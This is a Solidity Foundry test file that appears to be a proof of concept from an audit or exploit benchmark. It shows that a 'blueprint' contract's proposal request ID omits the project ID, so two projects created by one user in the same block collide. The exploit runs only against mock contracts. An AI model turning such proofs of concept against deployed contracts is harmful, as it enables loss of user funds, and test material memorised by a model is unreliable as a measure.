// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_185_L15b1_r2 is ExhibitHarness {
    address constant USER = address(0xBEEF);
    string constant BASE64 = "eyJ0eXBlIjoiREEifQ==";
    string constant URL = "https://app.crestal.network";

    function _setupPayment() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        mockToken.mint(USER, 1000e18);
        vm.prank(USER);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_specific_timing", 1);

        _setupPayment();

        address feeWallet = blueprint.feeCollectionWalletAddress();
        uint256 feeBefore = mockToken.balanceOf(feeWallet);

        // Same block (block.timestamp constant): proposal requestID omits projectId,
        // so two distinct projects from the same user with identical params collide.
        vm.startPrank(USER);
        blueprint.createAgentWithToken(keccak256("project-1"), BASE64, address(0), URL, address(mockToken));
        bytes32 r2 = blueprint.createProjectIDAndProposalRequest(keccak256("project-2"), BASE64, URL);
        bytes32 r3 = blueprint.createProjectIDAndProposalRequest(keccak256("project-3"), BASE64, URL);
        vm.stopPrank();

        uint256 feeAfter = mockToken.balanceOf(feeWallet);
        assertEq(feeAfter - feeBefore, 100e18, "fee not paid");

        assertEq(r2, r3, "proposal request IDs did not collide across projects");
    }
}
